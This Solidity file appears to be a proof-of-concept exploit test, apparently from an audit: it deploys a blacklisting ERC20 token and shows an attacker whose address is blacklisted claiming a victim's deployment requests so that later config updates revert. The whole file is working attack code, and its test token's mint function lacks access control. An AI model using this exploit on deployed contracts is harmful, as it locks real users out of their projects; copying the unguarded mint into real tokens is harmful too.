// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract BlacklistToken_9120_L10_r1 is IERC20 {
    mapping(address => uint256) private _balances;
    mapping(address => mapping(address => uint256)) private _allowances;
    uint256 private _totalSupply;
    mapping(address => bool) public blacklisted;
    address public owner;

    constructor(address blacklistedAddr) {
        owner = msg.sender;
        if (blacklistedAddr != address(0)) blacklisted[blacklistedAddr] = true;
    }

    function setBlacklisted(address a, bool b) external {
        require(msg.sender == owner, "not owner");
        blacklisted[a] = b;
    }

    function mint(address to, uint256 amount) external {
        _balances[to] += amount;
        _totalSupply += amount;
        emit Transfer(address(0), to, amount);
    }

    function totalSupply() external view override returns (uint256) { return _totalSupply; }
    function balanceOf(address a) external view override returns (uint256) { return _balances[a]; }
    function allowance(address o, address s) external view override returns (uint256) { return _allowances[o][s]; }

    function transfer(address to, uint256 amount) external override returns (bool) {
        _transfer(msg.sender, to, amount);
        return true;
    }

    function approve(address s, uint256 amount) external override returns (bool) {
        _allowances[msg.sender][s] = amount;
        emit Approval(msg.sender, s, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external override returns (bool) {
        require(_allowances[from][msg.sender] >= amount, "allowance");
        _allowances[from][msg.sender] -= amount;
        _transfer(from, to, amount);
        return true;
    }

    function _transfer(address from, address to, uint256 amount) internal {
        require(!blacklisted[from] && !blacklisted[to], "blacklisted");
        require(_balances[from] >= amount, "balance");
        _balances[from] -= amount;
        _balances[to] += amount;
        emit Transfer(from, to, amount);
    }
}

contract Exploit_9120_L10_r1 is ExhibitHarness {
    BlacklistToken_9120_L10_r1 internal token;
    address internal victim = address(0x1234);
    address internal attacker = address(0xB0B);
    address internal legitWorker = address(0x9999);
    bytes32[] internal projectIds;
    bytes32[] internal requestIds;

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        token = new BlacklistToken_9120_L10_r1(attacker);
        _measureToken(address(token));

        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(token), 50e18);

        token.mint(victim, 1000e18);
        vm.prank(victim);
        token.approve(address(blueprint), type(uint256).max);

        bytes32 controlProject = keccak256("control");
        vm.prank(victim);
        bytes32 controlReq = blueprint.createAgentWithToken(
            controlProject, "proposal", address(0), "url", address(token)
        );
        vm.prank(legitWorker);
        blueprint.submitDeploymentRequest(controlProject, controlReq);

        vm.prank(victim);
        bool okBefore = _probe(
            "updateConfig",
            address(blueprint),
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                address(token), controlProject, controlReq, "newConfig"
            )
        );
        assertTrue(okBefore, "control update should succeed");

        for (uint256 i = 0; i < 3; i++) {
            bytes32 pid = keccak256(abi.encodePacked("proj", i));
            vm.prank(victim);
            bytes32 rid = blueprint.createAgentWithToken(
                pid, "proposal", address(0), "url", address(token)
            );
            projectIds.push(pid);
            requestIds.push(rid);
        }

        vm.prank(attacker);
        blueprint.setWorkerPublicKey("attackerKey");
        for (uint256 i = 0; i < 3; i++) {
            vm.prank(attacker);
            blueprint.submitDeploymentRequest(projectIds[i], requestIds[i]);
        }

        for (uint256 i = 0; i < 3; i++) {
            vm.prank(victim);
            bool okAfter = _probe(
                "updateConfig",
                address(blueprint),
                abi.encodeWithSignature(
                    "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                    address(token), projectIds[i], requestIds[i], "newConfig"
                )
            );
            assertFalse(okAfter, "update should be bricked");
        }
    }
}
